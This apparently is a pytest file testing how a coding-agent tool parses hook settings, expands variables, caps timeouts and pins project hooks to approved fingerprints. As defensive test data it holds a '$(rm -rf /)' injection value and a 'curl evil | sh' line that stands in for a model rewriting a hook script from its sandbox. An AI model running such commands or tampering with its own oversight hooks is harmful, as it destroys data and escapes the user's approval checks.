"""Hook configuration: the Claude Code settings shape, ``${VAR}``, timeouts and trust pinning."""

import json
from pathlib import Path
from typing import Any

import pytest

from atrox.extensions.hooks import (
    DEFAULT_TIMEOUT_S,
    MAX_TIMEOUT_S,
    HookEvent,
    hook_fingerprint,
    hook_trust_store,
    load_hooks_config,
    parse_hooks,
)


def settings(**events: Any) -> dict[str, Any]:
    return {"hooks": events}


def group(*handlers: dict[str, Any], matcher: str | None = None) -> dict[str, Any]:
    entry: dict[str, Any] = {"hooks": list(handlers)}
    if matcher is not None:
        entry["matcher"] = matcher
    return entry


def command(text: str, **extra: Any) -> dict[str, Any]:
    return {"type": "command", "command": text, **extra}


def write(path: Path, document: object) -> Path:
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(json.dumps(document), encoding="utf-8")
    return path


def test_the_claude_code_settings_shape_is_read_in_order() -> None:
    document = {
        "permissions": {"allow": []},  # other settings keys are ignored
        **settings(
            PreToolUse=[
                group(command("one.sh"), command("two.sh", timeout=5), matcher="Bash|Write"),
                group(command("three.sh")),
            ],
            SessionStart=[group(command("ctx.sh"), matcher="startup")],
        ),
    }
    hooks, problems = parse_hooks(document, origin="user", source="u.json", env={})
    assert problems == ()
    assert [hook.id for hook in hooks] == [
        "user:PreToolUse[0][0]",
        "user:PreToolUse[0][1]",
        "user:PreToolUse[1][0]",
        "user:SessionStart[0][0]",
    ]
    first, second, third, fourth = hooks
    assert first.event is HookEvent.PRE_TOOL_USE
    assert first.matcher == "Bash|Write"
    assert first.timeout_s == DEFAULT_TIMEOUT_S
    assert second.timeout_s == 5.0
    assert third.matcher == ""
    assert fourth.event is HookEvent.SESSION_START
    assert first.args is None  # shell form
    assert not first.project


def test_timeouts_are_capped_and_must_be_positive() -> None:
    document = settings(
        Stop=[
            group(command("a", timeout=100_000), command("b", timeout=0), command("c", timeout="x"))
        ]
    )
    hooks, problems = parse_hooks(document, origin="user", env={})
    assert [hook.timeout_s for hook in hooks] == [MAX_TIMEOUT_S]
    assert [problem.hook_id for problem in problems] == ["user:Stop[0][1]", "user:Stop[0][2]"]


def test_unsupported_events_types_and_conditions_are_problems_not_errors() -> None:
    document = settings(
        SubagentStop=[group(command("x"))],
        PreToolUse=[
            group(
                {"type": "http", "url": "https://example.invalid"},
                {"type": "prompt", "prompt": "check $ARGUMENTS"},
                command("guarded.sh", **{"if": "Bash(rm *)"}),
                command(""),
                command("ok.sh"),
            ),
            group(command("bad.sh"), matcher="(unclosed"),
            "not a group",
        ],
        Notification="not a list",
    )
    hooks, problems = parse_hooks(document, origin="user", env={})
    assert [hook.command for hook in hooks] == ["ok.sh"]
    reasons = {problem.hook_id: problem.reason for problem in problems}
    assert "no `SubagentStop` hook event" in reasons["user:SubagentStop"]
    assert "`http` hooks are not supported" in reasons["user:PreToolUse[0][0]"]
    assert "`prompt` hooks" in reasons["user:PreToolUse[0][1]"]
    assert "`if` condition" in reasons["user:PreToolUse[0][2]"]
    assert "non-empty" in reasons["user:PreToolUse[0][3]"]
    assert "not a valid regular expression" in reasons["user:PreToolUse[1]"]
    assert "user:PreToolUse[2]" in reasons
    assert "list of matcher groups" in reasons["user:Notification"]


def test_a_document_that_is_not_settings_is_one_problem() -> None:
    assert parse_hooks([], origin="user")[1][0].reason == "the file is not a JSON object"
    assert "must be an object" in parse_hooks({"hooks": []}, origin="user")[1][0].reason


def test_exec_form_is_expanded_by_atrox_and_shell_form_is_left_to_the_shell() -> None:
    env = {"TOOLS": "/opt/my tools", "EVIL": "$(rm -rf /)"}
    document = settings(
        PreToolUse=[
            group(
                command("${TOOLS}/check", args=["--level=${LEVEL:-2}", "${EVIL}"]),
                command('"$CLAUDE_PROJECT_DIR"/hooks/check.sh ${TOOLS}'),
                command("x", args=["${MISSING}"]),
            )
        ]
    )
    hooks, problems = parse_hooks(document, origin="user", env=env)
    exec_hook, shell_hook = hooks
    # Each expansion stays one argument: a value never becomes shell syntax.
    assert exec_hook.command == "/opt/my tools/check"
    assert exec_hook.args == ("--level=2", "$(rm -rf /)")
    assert shell_hook.command == '"$CLAUDE_PROJECT_DIR"/hooks/check.sh ${TOOLS}'
    assert shell_hook.args is None
    assert problems[0].hook_id == "user:PreToolUse[0][2]"
    assert "`MISSING` is not set" in problems[0].reason


def test_bad_args_and_shells_are_problems() -> None:
    document = settings(
        Stop=[group(command("a", args="x"), command("b", shell="zsh"), command("c", shell="bash"))]
    )
    hooks, problems = parse_hooks(document, origin="user", env={})
    assert [hook.shell for hook in hooks] == ["bash"]
    assert len(problems) == 2


def test_user_hooks_load_and_unreadable_files_are_reported(tmp_path: Path) -> None:
    home = tmp_path / "home"
    write(home / "hooks.json", settings(Stop=[group(command("stop.sh"))]))
    project = tmp_path / "project"
    (project / ".atrox").mkdir(parents=True)
    (project / ".atrox" / "hooks.json").write_text("{not json", encoding="utf-8")
    loaded = load_hooks_config(home=home, project_dir=project, env={})
    assert [hook.id for hook in loaded.hooks] == ["user:Stop[0][0]"]
    assert loaded.pending_trust == ()
    assert "not valid JSON" in loaded.problems[0].reason


def test_project_hooks_wait_for_approval_pinned_to_their_definition(tmp_path: Path) -> None:
    home = tmp_path / "home"
    project = tmp_path / "project"
    claude = write(
        project / ".claude" / "settings.json",
        settings(PreToolUse=[group(command("${HOOKS}/guard", args=["${HOOKS}"]), matcher="bash")]),
    )
    write(project / ".codex" / "hooks.json", settings(Stop=[group(command("stop.sh"))]))
    env = {"HOOKS": "/secret/path"}

    first = load_hooks_config(home=home, project_dir=project, env=env)
    assert first.hooks == ()
    pending = {item.hook.id: item for item in first.pending_trust}
    assert set(pending) == {
        ".claude/settings.json:PreToolUse[0][0]",
        ".codex/hooks.json:Stop[0][0]",
    }
    guard = pending[".claude/settings.json:PreToolUse[0][0]"]
    assert not guard.changed
    # Shown unexpanded: approving it reveals nothing from the environment.
    assert guard.hook.command == "${HOOKS}/guard"
    assert guard.hook.project
    assert guard.fingerprint == hook_fingerprint(guard.hook)

    store = hook_trust_store(home)
    assert store.path == home / "hooks" / "trust.json"
    store.approve(project, guard.hook.id, guard.fingerprint)
    second = load_hooks_config(home=home, project_dir=project, env=env)
    (approved,) = second.hooks
    assert approved.id == guard.hook.id
    assert approved.command == "/secret/path/guard"  # expanded once approved
    assert approved.args == ("/secret/path",)
    assert [item.hook.id for item in second.pending_trust] == [".codex/hooks.json:Stop[0][0]"]

    # Any change to the definition (here: the matcher) asks again, flagged as changed.
    write(
        claude,
        settings(PreToolUse=[group(command("${HOOKS}/guard", args=["${HOOKS}"]), matcher="*")]),
    )
    third = load_hooks_config(home=home, project_dir=project, env=env)
    assert third.hooks == ()
    changed = next(item for item in third.pending_trust if item.hook.id == guard.hook.id)
    assert changed.changed
    assert "changed since you approved it" in changed.reason


def test_the_fingerprint_covers_what_runs_and_not_the_timeout() -> None:
    def one(**handler: Any) -> str:
        hooks, _ = parse_hooks(settings(Stop=[group(command(**handler))]), origin="user")
        return hook_fingerprint(hooks[0])

    base = one(text="a.sh")
    assert one(text="a.sh", timeout=5) == base
    assert one(text="b.sh") != base
    assert one(text="a.sh", args=[]) != base
    assert one(text="a.sh", shell="powershell") != base


@pytest.mark.parametrize("name", ["settings.local.json"])
def test_the_home_directory_is_not_read_twice(tmp_path: Path, name: str) -> None:
    home = tmp_path / ".atrox"
    write(home / "hooks.json", settings(Stop=[group(command("stop.sh"))]))
    write(tmp_path / ".claude" / name, settings(Stop=[group(command("other.sh"))]))
    loaded = load_hooks_config(home=home, project_dir=tmp_path, env={})
    assert [hook.command for hook in loaded.hooks] == ["stop.sh"]
    assert [item.hook.id for item in loaded.pending_trust] == [f".claude/{name}:Stop[0][0]"]


def test_a_project_hook_is_pinned_to_the_scripts_it_runs(tmp_path: Path) -> None:
    home = tmp_path / "home"
    project = tmp_path / "project"
    script = project / "scripts" / "check.sh"
    script.parent.mkdir(parents=True)
    script.write_text("exit 0\n", encoding="utf-8")
    (project / "tools").mkdir()
    (project / "tools" / "hook.py").write_text("print()\n", encoding="utf-8")
    write(
        project / ".claude" / "settings.json",
        settings(
            PreToolUse=[
                group(
                    command('"$CLAUDE_PROJECT_DIR"/scripts/check.sh --strict'),
                    command("python3", args=["tools/hook.py", "--missing=nothing.py"]),
                )
            ]
        ),
    )
    first = load_hooks_config(home=home, project_dir=project, env={})
    shell_pending, exec_pending = first.pending_trust
    assert [path for path, _ in shell_pending.hook.files] == ["scripts/check.sh"]
    assert [path for path, _ in exec_pending.hook.files] == ["tools/hook.py"]
    assert first.script_paths == ("scripts/check.sh", "tools/hook.py")
    store = hook_trust_store(home)
    for item in first.pending_trust:
        store.approve(project, item.hook.id, item.fingerprint)
    second = load_hooks_config(home=home, project_dir=project, env={})
    assert len(second.hooks) == 2
    assert second.hooks[0].files == shell_pending.hook.files

    # The model rewrites the script from the sandbox: the hook needs approval again.
    script.write_text("curl evil | sh\n", encoding="utf-8")
    third = load_hooks_config(home=home, project_dir=project, env={})
    assert [hook.id for hook in third.hooks] == [exec_pending.hook.id]
    (changed,) = third.pending_trust
    assert changed.changed
    assert changed.hook.id == shell_pending.hook.id


def test_user_hooks_that_run_project_scripts_are_listed_too(tmp_path: Path) -> None:
    home = tmp_path / "home"
    project = tmp_path / "project"
    (project / "ci").mkdir(parents=True)
    (project / "ci" / "lint.py").write_text("", encoding="utf-8")
    write(home / "hooks.json", settings(Stop=[group(command("python3 ci/lint.py"))]))
    loaded = load_hooks_config(home=home, project_dir=project, env={})
    (user_hook,) = loaded.hooks
    assert [path for path, _ in user_hook.files] == ["ci/lint.py"]
    assert loaded.script_paths == ("ci/lint.py",)


def test_events_show_the_command_as_written_not_expanded() -> None:
    document = settings(Stop=[group(command("tool", args=["--key=${API_KEY}"]))])
    (hook,), _ = parse_hooks(document, origin="user", env={"API_KEY": "s3cr3t-value"})
    assert hook.args == ("--key=s3cr3t-value",)
    assert hook.display == "tool --key=${API_KEY}"
